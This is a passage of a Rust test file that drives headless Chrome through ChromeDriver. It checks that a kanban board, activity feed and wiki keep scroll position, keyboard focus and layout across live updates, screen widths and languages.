//! assets/live.js and assets/canvas/ in a real browser: what people would lose if it broke. Each of these did break once, or nearly.
//!
//! They need Chrome or Chromium and its ChromeDriver, so a plain `cargo test` leaves them out:
//!
//!     cargo test --test browser -- --ignored
//!
//! ChromeDriver is the one in CHROMEWEBDRIVER, where GitHub's runners say theirs is, or else on the PATH. It is
//! driven over HTTP, with nothing in between. Waits are for something to happen, never for a time.

mod common;

use std::io::{BufRead, BufReader, Read, Write};
use std::net::{Shutdown, SocketAddr, TcpListener, TcpStream};
use std::path::PathBuf;
use std::process::{Child, Command, Stdio};
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::{Duration, Instant};

use common::{PASSWORD, World};
use feedme::service::board::cards;
use feedme::service::{Actor, Role, auth, workspaces};
use serde_json::{Value, json};
use tokio::runtime::Runtime;

const PATIENCE: Duration = Duration::from_secs(15);
/// How WebDriver names an element in JSON.
const ELEMENT: &str = "element-6066-11e4-a52e-4f735466cecf";
const PNG: &str = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

fn client() -> ureq::Agent {
    ureq::Agent::config_builder()
        .http_status_as_error(false)
        .timeout_global(Some(Duration::from_secs(60)))
        .build()
        .new_agent()
}

// ---- feedme, with an agent at work ----

struct Site {
    w: World,
    /// Dropping it drops every connection, as a server that ends does.
    runtime: Option<Runtime>,
    address: SocketAddr,
    agent_id: String,
    token: String,
    client: ureq::Agent,
}

impl Site {
    fn new() -> Self {
        let w = World::new();
        let agent = w.agent("casa", "codex", Role::Member);
        let mut site = Self {
            w,
            runtime: None,
            address: "127.0.0.1:0".parse().unwrap(),
            agent_id: agent.id,
            token: agent.token,
            client: client(),
        };
        site.start();
        site
    }

    fn start(&mut self) {
        let runtime = Runtime::new().unwrap();
        let listener = runtime.block_on(async {
            let start = Instant::now();
            loop {
                match tokio::net::TcpListener::bind(self.address).await {
                    Ok(listener) => break listener,
                    // Its connections from before may take a moment to go.
                    Err(e) if start.elapsed() > PATIENCE => panic!("{e}"),
                    Err(_) => tokio::time::sleep(Duration::from_millis(20)).await,
                }
            }
        });
        self.address = listener.local_addr().unwrap();
        let service = self.w.router();
        let service = service.into_make_service_with_connect_info::<SocketAddr>();
        runtime.spawn(async move { axum::serve(listener, service).await });
        self.runtime = Some(runtime);
    }

    fn stop(&mut self) {
        self.runtime.take().unwrap().shutdown_background();
    }

    fn url(&self, path: &str) -> String {
        format!("http://{}{path}", self.address)
    }

    fn send(&self, method: &str, path: &str, body: &[u8]) -> Value {
        let request = ureq::http::Request::builder()
            .method(method)
            .uri(self.url(&format!("/api/v1/workspaces/casa{path}")))
            .header("Authorization", format!("Bearer {}", self.token))
            .header("Content-Type", "application/json")
            .body(body)
            .unwrap();
        let mut answer = self.client.run(request).unwrap();
        let text = answer.body_mut().read_to_string().unwrap();
        assert!(answer.status().is_success(), "{method} {path}: {text}");
        serde_json::from_str(&text).unwrap_or(Value::Null)
    }

    /// What the agent does.
    fn agent(&self, method: &str, path: &str, body: Value) -> Value {
        self.send(method, path, body.to_string().as_bytes())
    }

    /// A new card, by its key and id.
    fn card(&self, title: &str) -> (String, String) {
        let card = self.agent("POST", "/cards", json!({ "title": title }));
        let field = |name: &str| card[name].as_str().unwrap().to_owned();
        (field("key"), field("id"))
    }

    fn comment(&self, card: &str, body: &str) {
        self.agent(
            "POST",
            &format!("/cards/{card}/comments"),
            json!({ "body": body }),
        );
    }
}

// ---- The browser ----

struct Browser {
    driver: Child,
    session: String,
    client: ureq::Agent,
}

impl Drop for Browser {
    fn drop(&mut self) {
        // The driver leaves the browser running if it is only killed.
        let _ = self.client.delete(&self.session).call();
        let _ = self.driver.kill();
        let _ = self.driver.wait();
    }
}

fn chromedriver() -> PathBuf {
    let folder = std::env::var_os("CHROMEWEBDRIVER").map(PathBuf::from);
    folder.unwrap_or_default().join("chromedriver")
}

/// ChromeDriver and its port, unless it ended without one.
fn start_driver() -> Option<(Child, u16)> {
    let mut driver = Command::new(chromedriver())
        .arg("--port=0")
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .expect("these tests need ChromeDriver: see the top of tests/browser.rs");
    let mut lines = BufReader::new(driver.stdout.take().unwrap()).lines();
    let port = lines.by_ref().map(Result::unwrap).find_map(|line| {
        let (_, port) = line.split_once("started successfully on port ")?;
        port.trim_end_matches('.').parse::<u16>().ok()
    });
    let Some(port) = port else {
        driver.wait().unwrap();
        return None;
    };
    std::thread::spawn(move || lines.for_each(drop));
    Some((driver, port))
}

impl Browser {
    fn new() -> Self {
        // It takes a port that is free in IPv6, and ends if IPv4 has it in use: then another one is.
        let (driver, port) = (0..20)
            .find_map(|_| start_driver())
            .expect("ChromeDriver's port");
        let root = format!("http://127.0.0.1:{port}");
        let options = json!({
            "args": [
                "--headless=new", "--no-sandbox", "--disable-gpu", "--disable-dev-shm-usage",
                "--window-size=1280,900", "--lang=en-US", "--force-prefers-reduced-motion",
            ],
        });
        let wanted = json!({"capabilities": {"alwaysMatch": {"goog:chromeOptions": options}}});
        let mut browser = Self {
            driver,
            session: String::new(),
            client: client(),
        };
        let new = browser.request("POST", format!("{root}/session"), &wanted);
        let id = new["sessionId"].as_str().unwrap();
        browser.session = format!("{root}/session/{id}");
        browser
    }

    /// Signed in as ana, in English.
    fn of(site: &Site) -> Self {
        Self::signed_in(site, "ana")
    }

    fn signed_in(site: &Site, username: &str) -> Self {
        Self::signed_in_at(site, username, &site.url("/healthz"))
    }

    /// At an address that may have another name for the same server.
    fn signed_in_at(site: &Site, username: &str, healthz: &str) -> Self {
        let browser = Self::new();
        browser.open(healthz);
        let session = auth::log_in(&site.w.app, username, PASSWORD, "test").unwrap();
        let cookie =
            json!({"name": "feedme_session", "value": session, "path": "/", "httpOnly": true});
        browser.post("cookie", &json!({ "cookie": cookie }));
        browser
    }

    fn request(&self, method: &str, url: String, body: &Value) -> Value {
        let request = ureq::http::Request::builder().method(method).uri(&url);
        let request = request.header("Content-Type", "application/json");
        let mut answer = match method {
            "GET" => self.client.run(request.body(()).unwrap()),
            _ => self.client.run(request.body(body.to_string()).unwrap()),
        }
        .unwrap();
        let mut json: Value =
            serde_json::from_str(&answer.body_mut().read_to_string().unwrap()).unwrap();
        assert!(
            answer.status().is_success(),
            "{method} {url} {body}: {json}"
        );
        json["value"].take()
    }

    fn post(&self, path: &str, body: &Value) -> Value {
        self.request("POST", format!("{}/{path}", self.session), body)
    }

    /// Of Chrome's own protocol.
    fn chrome(&self, command: &str, params: Value) -> Value {
        self.post(
            "goog/cdp/execute",
            &json!({ "cmd": command, "params": params }),
        )
    }

    fn open(&self, url: &str) {
        self.post("url", &json!({ "url": url }));
    }

    /// Opens a page, and waits until it follows what happens.
    fn follow(&self, url: &str) {
        self.open(url);
        self.wait(
            "the stream",
            "document.documentElement.dataset.stream === 'on'",
        );
    }

    /// Once the script has answered: if the page leaves before that, ChromeDriver runs it again, and goes back twice.
    fn back(&self) {
        self.run("setTimeout(() => history.back())");
    }

    /// The value of an expression in the page.
    fn see(&self, expression: &str) -> Value {
        let script = format!("return ({expression})");
        self.post("execute/sync", &json!({ "script": script, "args": [] }))
    }

    fn run(&self, statements: &str) {
        self.post("execute/sync", &json!({ "script": statements, "args": [] }));
    }

    fn holds(&self, expression: &str) -> bool {
        self.see(&format!("!!({expression})")) == true
    }

    #[track_caller]
    fn wait(&self, what: &str, expression: &str) {
        self.wait_for(PATIENCE, what, expression);
    }

    #[track_caller]
    fn wait_for(&self, patience: Duration, what: &str, expression: &str) {
        let start = Instant::now();
        while !self.holds(expression) {
            if start.elapsed() > patience {
                let page = self.see("document.body.innerText");
                panic!(
                    "{what} never came: {expression}\n{}",
                    page.as_str().unwrap_or("")
                );
            }
            std::thread::sleep(Duration::from_millis(20));
        }
    }

    fn find(&self, css: &str) -> String {
        let found = self.post("element", &json!({"using": "css selector", "value": css}));
        found[ELEMENT].as_str().unwrap().to_owned()
    }

    /// With the mouse: refused if something covers it.
    fn click(&self, css: &str) {
        self.post(&format!("element/{}/click", self.find(css)), &json!({}));
    }

    /// Twice, 150 ms apart, as people do when nothing seems to happen.
    fn click_twice(&self, css: &str) {
        let at = json!({ ELEMENT: self.find(css) });
        let (down, up) = (
            json!({"type": "pointerDown", "button": 0}),
            json!({"type": "pointerUp", "button": 0}),
        );
        let clicks = json!([{"type": "pointer", "id": "mouse", "actions": [
            {"type": "pointerMove", "origin": at, "x": 0, "y": 0, "duration": 0},
            down, up, {"type": "pause", "duration": 150}, down, up,
        ]}]);
        self.post("actions", &json!({ "actions": clicks }));
    }

    /// How long each answer takes to come, in milliseconds.
    fn slow(&self, latency: u32) {
        self.chrome("Network.enable", json!({}));
        let conditions = json!({"offline": false, "latency": latency, "downloadThroughput": -1, "uploadThroughput": -1});
        self.chrome("Network.emulateNetworkConditions", conditions);
    }

    fn width(&self, width: u32) {
        let phone = json!({"width": width, "height": 800, "deviceScaleFactor": 1, "mobile": false});
        self.chrome("Emulation.setDeviceMetricsOverride", phone);
    }

    fn type_in(&self, css: &str, text: &str) {
        self.post(
            &format!("element/{}/value", self.find(css)),
            &json!({ "text": text }),
        );
    }

    /// A key, to whatever has the focus.
    fn press(&self, key: &str) {
        let actions = json!([{"type": "key", "id": "keyboard", "actions": [
            {"type": "keyDown", "value": key}, {"type": "keyUp", "value": key},
        ]}]);
        self.post("actions", &json!({ "actions": actions }));
    }

    /// A page that is loaded again is another one: it forgets this.
    fn mark(&self) {
        self.run("window.mark = 'the same page'");
    }

    fn is_marked(&self) -> bool {
        self.holds("window.mark === 'the same page'")
    }
}

const TAB: &str = "\u{E004}";
const ENTER: &str = "\u{E007}";
const ESCAPE: &str = "\u{E00C}";
const END: &str = "\u{E010}";

// ---- Live updates ----

#[test]
#[ignore = "needs ChromeDriver"]
fn a_board_follows_the_agents_and_stays_where_it_was() {
    let site = Site::new();
    for n in 0..12 {
        site.card(&format!("Card {n}"));
    }
    let (key, id) = site.card("Move me");
    let browser = Browser::of(&site);
    // A phone, where a column fills the screen: a swap once took people back to the first one.
    browser.width(390);
    browser.follow(&site.url("/w/casa/board"));
    browser.mark();
    browser.run("const b = document.querySelector('#columns'); b.scrollTo({left: b.scrollWidth, behavior: 'instant'})");
    let scrolled = browser.see("document.querySelector('#columns').scrollLeft");
    assert!(scrolled.as_f64().unwrap() > 100.0, "{scrolled}");

    site.agent("POST", "/cards/claim", json!({ "card": key }));
    browser.wait(
        "the claim",
        &format!("document.querySelector('#card-{id}.working')"),
    );
    site.agent("POST", &format!("/cards/{key}/complete"), json!({}));
    let last = "document.querySelector('.column:last-child')";
    browser.wait(
        "the move",
        &format!("{last}.contains(document.querySelector('#card-{id}'))"),
    );
    assert_eq!(
        browser.see("document.querySelector('#columns').scrollLeft"),
        scrolled
    );
    // Only what is new is shown as new.
    let (_, new) = site.card("Brand new");
    browser.wait(
        "the new card",
        &format!("document.querySelector('#card-{new}.is-new')"),
    );
    assert!(!browser.holds(&format!("document.querySelector('#card-{id}.is-new')")));
    assert!(browser.is_marked(), "the page was loaded again");
}

/// Where the top of an element is on the screen.
fn top_of(browser: &Browser, css: &str) -> f64 {
    let top = browser.see(&format!(
        "document.querySelector('{css}').getBoundingClientRect().top"
    ));
    top.as_f64().unwrap()
}

/// Scrolls until an element is this far from the top of the screen.
fn scroll_to(browser: &Browser, css: &str, top: u32) {
    let by = top_of(browser, css) - f64::from(top);
    // On a wide screen each column of the board scrolls by itself.
    browser.run(&format!(
        "const list = document.querySelector('{css}').closest('.cards');
        (list?.scrollHeight > list?.clientHeight ? list : window).scrollBy({{ top: {by}, behavior: 'instant' }})"
    ));
    assert!((top_of(browser, css) - f64::from(top)).abs() < 2.0, "{css}");
}

/// Eight cards, each created, claimed and finished. The last one's id.
fn finish_eight(site: &Site) -> String {
    let mut last = String::new();
    for n in 0..8 {
        let (key, id) = site.card(&format!("Later {n}"));
        site.agent("POST", "/cards/claim", json!({ "card": key }));
        site.agent("POST", &format!("/cards/{key}/complete"), json!({}));
        last = id;
    }
    last
}

#[test]
#[ignore = "needs ChromeDriver"]
fn the_line_being_read_stays_where_it_is() {
    let site = Site::new();
    for n in 0..45 {
        site.card(&format!("Card {n}"));
    }
    let browser = Browser::of(&site);
    // The last one leaves the first fifty meanwhile.
    for line in [20, 44] {
        browser.follow(&site.url("/w/casa/activity"));
        let id = browser.see(&format!(
            "document.querySelectorAll('.activity')[{line}].id"
        ));
        let read = format!("#{}", id.as_str().unwrap());
        browser.run(&format!(
            "document.querySelector('{read}').scrollIntoView({{ block: 'center', behavior: 'instant' }})"
        ));
        let top = top_of(&browser, &read);
        finish_eight(&site);
        browser.wait(
            "all that is new",
            "/completed.*Later 7/.test(document.querySelector('.activity').textContent)",
        );
        let now = top_of(&browser, &read);
        assert!((now - top).abs() < 2.0, "line {line}: from {top} to {now}");
    }
    // Who is at the top is there to see what is new.
    browser.run("scrollTo({ top: 0, behavior: 'instant' })");
    site.card("At the top");
    browser.wait(
        "the new line",
        "document.querySelector('.activity.is-new')?.textContent.includes('At the top')",
    );
    assert_eq!(browser.see("scrollY"), 0);
    assert!(top_of(&browser, ".activity") > 0.0);
}

#[test]
#[ignore = "needs ChromeDriver"]
fn the_card_being_read_stays_where_it_is() {
    let site = Site::new();
    let mut done = Vec::new();
    for n in 0..30 {
        let (key, id) = site.card(&format!("Card {n}"));
        site.agent("POST", "/cards/claim", json!({ "card": key }));
        site.agent("POST", &format!("/cards/{key}/complete"), json!({}));
        done.push(id);
    }
    let read = format!("#card-{}", done[15]);
    let browser = Browser::of(&site);
    let there = |id: &str| format!("document.querySelector('.column:last-child #card-{id}')");
    for width in [1280, 390] {
        browser.width(width);
        browser.follow(&site.url("/w/casa/board"));
        browser.run("const b = document.querySelector('#columns'); b.scrollTo({left: b.scrollWidth, behavior: 'instant'})");
        scroll_to(&browser, &read, 300);
        let last = finish_eight(&site);
        browser.wait("the last card", &there(&last));
        let now = top_of(&browser, &read);
        assert!((now - 300.0).abs() < 2.0, "{width} wide: at {now}");
    }

    // Where the columns scroll together, of two that change, the one under the pointer is the one being read.
    let mut waiting = Vec::new();
    for n in 0..30 {
        waiting.push(site.card(&format!("Waiting {n}")));
    }
    browser.width(800);
    browser.follow(&site.url("/w/casa/board"));
    let waits = format!("#card-{}", waiting[15].1);
    for (n, read) in [read, waits].iter().enumerate() {
        scroll_to(&browser, read, 300);
        let at = json!({ ELEMENT: browser.find(read) });
        let to = json!([{"type": "pointer", "id": "mouse", "actions": [
            {"type": "pointerMove", "origin": at, "x": 0, "y": 0, "duration": 0},
        ]}]);
        browser.post("actions", &json!({ "actions": to }));
        let (key, id) = &waiting[n];
        site.agent("POST", "/cards/claim", json!({ "card": key }));
        site.agent("POST", &format!("/cards/{key}/complete"), json!({}));
        browser.wait("the move", &there(id));
        let now = top_of(&browser, read);
        assert!((now - 300.0).abs() < 2.0, "{read}: at {now}");
    }
}

#[test]
#[ignore = "needs ChromeDriver"]
fn the_tree_of_pages_stays_where_it_was_scrolled_to() {
    let site = Site::new();
    let page = |title: &str| {
        site.agent(
            "POST",
            "/pages",
            json!({ "title": title, "body": "text\n\n".repeat(80), "position": 0 }),
        )
    };
    for n in 10..70 {
        page(&format!("Page {n}"));
    }
    let browser = Browser::of(&site);
    browser.follow(&site.url("/w/casa/pages/page-10"));
    let read = ".wiki-side a[href$=\"/page-50\"]";
    browser.run(&format!(
        "document.querySelector('{read}').scrollIntoView({{ block: 'center', behavior: 'instant' }})"
    ));
    browser.run("scrollTo({ top: 0, behavior: 'instant' })");
    let top = top_of(&browser, read);
    page("A page before them");
    browser.wait(
        "the new page",
        "document.querySelector('.wiki-side a[href$=\"/a-page-before-them\"]')",
    );
    let now = top_of(&browser, read);
    assert!((now - top).abs() < 2.0, "from {top} to {now}");

    // It is beside the text, which does not move when only the tree changes.
    browser.run("document.querySelector('.wiki-side').scrollTop = 0; scrollTo({ top: 500, behavior: 'instant' })");
    page("Another before them");
    browser.wait(
        "the other page",
        "document.querySelector('.wiki-side a[href$=\"/another-before-them\"]')",
    );
    assert_eq!(browser.see("scrollY"), 500);
}

#[test]
#[ignore = "needs ChromeDriver"]
fn the_keyboard_s_focus_survives_an_update() {
    let site = Site::new();
    // Each comment links to the same agent twice: its avatar, which the keyboard skips, and its name.
    let (key, _) = site.card("Talk");
    for n in 0..3 {
        site.comment(&key, &format!("comment {n}"));
    }
    let browser = Browser::of(&site);
    browser.follow(&site.url(&format!("/w/casa/cards/{key}")));
    let link = "[...document.querySelectorAll('.comment')][1].querySelector('header a[href]:not([tabindex=\"-1\"])')";
    browser.run(&format!(
        "{link}.focus(); window.before = document.activeElement"
    ));
    let place = "document.activeElement.closest('.comment')?.id + document.activeElement.getAttribute('href')
        + document.activeElement.tabIndex";
    let before = browser.see(place);

    site.comment(&key, "one more");
    browser.wait(
        "the comment",
        "document.querySelectorAll('.comment').length === 4",
    );
    assert!(
        !browser.holds("window.before.isConnected"),
        "nothing was swapped"
    );
    assert_eq!(browser.see(place), before);

    // The same on the board, where the next Tab goes on from there.
    let (_, first) = site.card("First");
    let (_, second) = site.card("Second");
    browser.follow(&site.url("/w/casa/board"));
    browser.run(&format!(
        "document.querySelector('#card-{first} a').focus()"
    ));
    let (_, third) = site.card("Third");
    browser.wait(
        "the card",
        &format!("document.querySelector('#card-{third}')"),
    );
    let focused = "document.activeElement.closest('.card')?.id";
    assert_eq!(browser.see(focused), format!("card-{first}"));
    browser.press(TAB);
    assert_eq!(browser.see(focused), format!("card-{second}"));
}

/// What has no address, or whose address changes with the card, keeps the focus too.
#[test]
#[ignore = "needs ChromeDriver"]
fn a_button_and_the_link_to_a_moved_card_s_column_keep_the_focus() {
    let site = Site::new();
    let card = json!({"title": "Code", "description": "```sh\nls\n```\n\n```sh\npwd\n```"});
    let card = site.agent("POST", "/cards", card);
    let key = card["key"].as_str().unwrap();
    let browser = Browser::of(&site);
    browser.follow(&site.url(&format!("/w/casa/cards/{key}")));
    let copy = "document.querySelectorAll('.card-page .copy button')[1]";
    browser.run(&format!("{copy}.focus(); window.before = {copy}"));
    site.comment(key, "one");
    browser.wait("the update", "!before.isConnected");
    assert!(browser.holds(&format!("document.activeElement === {copy}")));

    let link = "document.querySelector('.column-link')";
    browser.run(&format!("{link}.focus(); window.before = {link}"));
    site.agent("POST", "/cards/claim", json!({ "card": key }));
    browser.wait("the move", &format!("{link}.href !== before.href"));
    assert!(browser.holds(&format!("document.activeElement === {link}")));
}

/// With ten boards, the tab of the open one is in sight, and a name of one long word stays in its column.
#[test]
#[ignore = "needs ChromeDriver"]
fn many_boards_and_long_names_fit() {
    let site = Site::new();
    let mut last = String::new();
    for n in 0..10 {
        let board = json!({ "name": format!("A board of the team {n}") });
        let board = site.agent("POST", "/boards", board);
        last = board["id"].as_str().unwrap().to_owned();
    }
    let column = json!({"name": "Donaudampfschifffahrtselektrizitätenhauptwerk", "kind": "doing"});
    site.agent("POST", &format!("/boards/{last}/columns"), column);
    let browser = Browser::of(&site);
    for width in [1280, 390] {
        browser.width(width);
        browser.follow(&site.url(&format!("/w/casa/board?board={last}")));
        assert!(browser.holds("document.querySelector('.tabs').scrollWidth > innerWidth"));
        assert!(browser.holds(
            "(({ left, right }) => left >= 0 && right <= innerWidth)
             (document.querySelector('.tabs [aria-current]').getBoundingClientRect())"
        ));
        assert!(browser.holds(
            "[...document.querySelectorAll('.column h2')].every((head) => head.scrollWidth <= head.clientWidth)"
        ));
        assert!(browser.holds("document.documentElement.scrollWidth <= innerWidth"));
    }
}

/// Six places, the field to search and a long name of the workspace, in the languages with the shortest and the longest
/// words: no page scrolls sideways, and the name is whole. With a longer one, that is what is cut.
#[test]
#[ignore = "needs ChromeDriver"]
fn the_bar_has_room_for_a_long_name() {
    let site = Site::new();
    let browser = Browser::of(&site);
    browser.chrome("Network.enable", json!({}));
    let fits = "document.documentElement.scrollWidth <= document.documentElement.clientWidth";
    let whole = "(({ scrollWidth, clientWidth }) => scrollWidth <= clientWidth)(document.querySelector('.switcher .name'))";
    for (name, is_whole) in [
        ("Livraria Horizonte Azul", true),
        (
            "Livraria Horizonte Azul e Papelaria do Centro Antigo",
            false,
        ),
    ] {
        workspaces::rename(&site.w.app, &site.w.root, "casa", name).unwrap();
        for language in ["en", "pt-BR", "ru"] {
            let headers = json!({"headers": {"Accept-Language": language}});
            browser.chrome("Network.setExtraHTTPHeaders", headers);
            browser.width(1280);
            browser.open(&site.url("/w/casa/board"));
            assert_eq!(browser.see("document.documentElement.lang"), language);
            // As beside a page that is longer than the screen, which leaves less for the bar.
            browser.run("document.documentElement.style.overflowY = 'scroll'");
            for width in [901, 1100, 1101, 1180, 1181, 1260, 1261, 1280] {
                browser.width(width);
                assert!(browser.holds(fits), "{name} in {language} at {width}");
                assert_eq!(
                    browser.holds(whole),
                    is_whole,
                    "{name} in {language} at {width}"
                );
            }
        }
    }
}

impl Site {
    /// With a second project, whose name has these words.
    fn project(&self, name: &str) -> String {
        let made = self.agent("POST", "/projects", json!({ "name": name }));
        made["slug"].as_str().unwrap().to_owned()
    }

    /// A new card of a project, by its id.
    fn card_in(&self, project: &str, title: &str) -> String {
        let card = json!({ "title": title, "project": project });
        self.agent("POST", "/cards", card)["id"]
            .as_str()
            .unwrap()
            .to_owned()
    }
}

/// The names of a workspace and of its project share what there is: both can be told, in every language, and the bar is
/// never wider than the screen.
#[test]
#[ignore = "needs ChromeDriver"]
fn the_bar_has_room_for_a_project_too() {
    let site = Site::new();
    let browser = Browser::of(&site);
    browser.chrome("Network.enable", json!({}));
    let long = "Livraria Horizonte Azul e Papelaria do Centro Antigo";
    let slug = site.project(&format!("App {long}"));
    let fits = "document.documentElement.scrollWidth <= innerWidth";
    // How much of each name can be seen, and nothing over another thing.
    let names = "[...document.querySelectorAll('.switcher .name')].map((name) => name.clientWidth)";
    let apart =
        "[...document.querySelectorAll('.shell > :is(button, .find, .language), .shell > nav')]
        .filter((part) => part.offsetWidth && getComputedStyle(part).position !== 'fixed')
        .map((part) => part.getBoundingClientRect())
        .every((part, at, all) => !at || part.left >= all[at - 1].right - 1)";
    for name in ["Casa", long] {
        workspaces::rename(&site.w.app, &site.w.root, "casa", name).unwrap();
        for language in ["en", "pt-BR", "ru"] {
            let headers = json!({"headers": {"Accept-Language": language}});
            browser.chrome("Network.setExtraHTTPHeaders", headers);
            browser.width(1280);
            for path in [&format!("p/{slug}/board"), "activity"] {
                browser.open(&site.url(&format!("/w/casa/{path}")));
                for width in [320, 390, 900, 901, 1100, 1101, 1200, 1440] {
                    browser.width(width);
                    let at = format!("{name} in {language} at {width}, {path}");
                    assert!(browser.holds(fits), "{at}");
                    assert!(browser.holds(apart), "{at}");
                    let names = browser.see(names);
                    let names: Vec<f64> = names
                        .as_array()
                        .unwrap()
                        .iter()
                        .filter_map(Value::as_f64)
                        .collect();
                    assert!(
                        names.len() == 2 && names.iter().all(|name| *name >= 30.0),
                        "{at}: {names:?}"
                    );
                }
            }
        }
    }
}

/// With the keyboard alone, and on a phone: to the project, and from its board and its wiki to the other's.
#[test]
#[ignore = "needs ChromeDriver"]
fn the_projects_are_switched_by_keyboard_and_on_a_phone() {
    let site = Site::new();
    site.card("At home");
    site.project("Site");
    site.card_in("site", "On the web");
    let browser = Browser::of(&site);
    let button = "document.activeElement.matches('.project-switcher')";
    let open = "document.querySelector('.projects-menu:popover-open')";
    let path = |path: &str| format!("location.pathname === '/w/casa/p/{path}'");
    for width in [1280, 390] {
        browser.width(width);
        browser.follow(&site.url("/w/casa/board"));
        assert!(browser.holds(&path("casa/board")));
        let mut tabs = 0;
        while !browser.holds(button) {
            browser.press(TAB);
            tabs += 1;
            assert!(tabs < 6, "the bar comes first");
        }
        browser.press(ENTER);
        browser.wait("the menu", open);
        // All of it is on the screen, over whatever is there.
        assert!(browser.holds(&format!(
            "(({{ left, right, top }}) => left >= 0 && right <= innerWidth && top > 0)({open}.getBoundingClientRect())"
        )));
        browser.press(ESCAPE);
        assert!(!browser.holds(open) && browser.holds(button), "at {width}");
        browser.press(ENTER);
        browser.wait("the menu", open);
        browser.press(TAB);
        assert!(browser.holds("document.activeElement.textContent === 'Casa' && document.activeElement.ariaCurrent === 'true'"));
        browser.press(TAB);
        browser.press(ENTER);
        browser.wait("the other board", &path("site/board"));
        browser.wait(
            "its card",
            "document.querySelector('.card-title')?.textContent.includes('On the web')",
        );
        assert_eq!(
            browser.see("document.querySelector('.project-switcher .name').textContent"),
            "Site"
        );
        // The same with the mouse or a finger, from a wiki.
        browser.open(&site.url("/w/casa/p/site/wiki"));
        browser.click(".project-switcher");
        browser.wait("the menu", open);
        browser.click(".projects-menu a[href='/w/casa/p/casa/wiki']");
        browser.wait("the other wiki", &path("casa/wiki"));
        // The activity is of all, and leads back to where one was.
        browser.click("nav a[href='/w/casa/activity']");
        browser.wait("the activity", "location.pathname === '/w/casa/activity'");
        browser.open(&site.url("/w/casa/p/site/board"));
        browser.click("nav a[href='/w/casa/activity']");
        browser.wait("the activity", "location.pathname === '/w/casa/activity'");
        browser.click(".shell nav a:first-child");
        browser.wait("the board again", &path("site/board"));
    }
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_project_is_followed_while_another_changes() {
    let site = Site::new();
    site.project("Site");
    site.card_in("casa", "At home");
    let mut last = String::new();
    for n in 0..30 {
        last = site.card_in("site", &format!("On the web {n}"));
    }
    let browser = Browser::of(&site);
    browser.follow(&site.url("/w/casa/p/site/board"));
    browser.mark();
    let column = "document.querySelector('.cards')";
    browser.run(&format!("{column}.scrollTo({{top: 300, behavior: 'instant'}}); window.held = document.querySelector('#card-{last}')"));
    let scrolled = browser.see(&format!("{column}.scrollTop"));
    assert!(scrolled.as_f64().unwrap() > 200.0, "{scrolled}");
    // The other project's card comes to no board here: the region is fetched again, and says the same.
    let theirs = site.card_in("casa", "Another at home");
    let region = "document.querySelector('[data-live]')";
    browser.wait(
        "the swap",
        &format!("window.held !== document.querySelector('#card-{last}')"),
    );
    assert!(!browser.holds(&format!("document.querySelector('#card-{theirs}')")));
    assert!(!browser.holds(&format!("{region}.textContent.includes('at home')")));
    assert_eq!(browser.see(&format!("{column}.scrollTop")), scrolled);
    assert!(!browser.holds("document.querySelector('.is-new')"));
    let ours = site.card_in("site", "Brand new");
    browser.wait(
        "our card",
        &format!("document.querySelector('#card-{ours}.is-new')"),
    );
    assert!(browser.is_marked(), "the page was loaded again");

    // The wiki, with the tree beside it.
    let page = |project: &str, title: &str| {
        let new = json!({ "title": title, "project": project, "body": "text" });
        site.agent("POST", "/pages", new)["id"]
            .as_str()
            .unwrap()
            .to_owned()
    };
    page("casa", "Guide");
    let open = page("site", "Elsewhere");
    browser.follow(&site.url("/w/casa/pages/elsewhere"));
    browser.mark();
    let tree = "document.querySelector('.wiki-side').textContent";
    page("casa", "Another guide");
    page("site", "Decisions");
    browser.wait("our page", &format!("{tree}.includes('Decisions')"));
    assert!(!browser.holds(&format!("{tree}.includes('guide')")));
    assert!(browser.is_marked(), "the page was loaded again");
    // It goes to the other project, and the tab with it.
    site.agent(
        "POST",
        &format!("/pages/{open}/move"),
        json!({ "place": "wiki", "project": "casa" }),
    );
    browser.wait(
        "the other project",
        "document.querySelector('.project-switcher .name').textContent === 'Casa'",
    );
    browser.wait(
        "its tree",
        &format!("{tree}.includes('Another guide') && !{tree}.includes('Decisions')"),
    );
}

/// The table scrolls by itself on a phone, so a column has room for the longest word of its head.
#[test]
#[ignore = "needs ChromeDriver"]
fn the_heads_of_the_ranking_break_between_words() {
    let site = Site::new();
    site.card("First");
    let browser = Browser::of(&site);
    browser.chrome("Network.enable", json!({}));
    // The words that are on more than one line.
    let broken = "[...document.querySelectorAll('.usage thead th:has(a)')].flatMap((head) => {
        const text = head.querySelector('a').firstChild;
        return [...text.data.matchAll(/\\S+/g)].filter(({ 0: word, index }) => {
            const range = document.createRange();
            range.setStart(text, index);
            range.setEnd(text, index + word.length);
            return new Set([...range.getClientRects()].map(({ top }) => top)).size > 1;
        }).map(([word]) => word);
    })";
    for language in ["en", "pt-BR", "ru"] {
        let headers = json!({"headers": {"Accept-Language": language}});
        browser.chrome("Network.setExtraHTTPHeaders", headers);
        for sort in ["cards_created", "cards_finished", "comments"] {
            browser.open(&site.url(&format!("/w/casa/analytics?sort={sort}")));
            assert_eq!(browser.see("document.documentElement.lang"), language);
            let heads = "document.querySelectorAll('.usage thead a').length";
            assert_eq!(browser.see(heads), 5);
            for width in [320, 390, 768, 1440] {
                browser.width(width);
                let at = format!("by {sort} in {language} at {width}");
                assert_eq!(browser.see(broken), json!([]), "{at}");
                assert!(
                    browser.holds("document.documentElement.scrollWidth <= innerWidth"),
                    "{at}"
                );
            }
        }
    }
}

/// A link that sorts loads the page again: the focus stays on it, in sight. One of the period is at the top, and does not.
#[test]
#[ignore = "needs ChromeDriver"]
fn sorting_the_ranking_keeps_the_focus() {
    let site = Site::new();
    site.card("First");
    let browser = Browser::of(&site);
    browser.width(390);
    browser.open(&site.url("/w/casa/analytics"));
    assert!(browser.holds("document.activeElement === document.body && scrollY === 0"));
    let link = ".usage thead a[href*='sort=comments']";
    browser.run(&format!(
        "document.querySelector(\"{link}\").focus({{ behavior: 'instant' }})"
    ));
    browser.press(ENTER);
    browser.wait(
        "the focus",
        "location.search.includes('sort=comments') && document.activeElement.matches('.usage [aria-sort] a')",
    );
    browser.wait(
        "the heading",
        "scrollY > 0 && (({ top, bottom, left, right }) => top >= 0 && bottom <= innerHeight && left >= 0 && right <= innerWidth)
         (document.activeElement.getBoundingClientRect())",
    );
    browser.run("document.querySelector('nav.period a').click()");
    browser.wait(
        "the period",
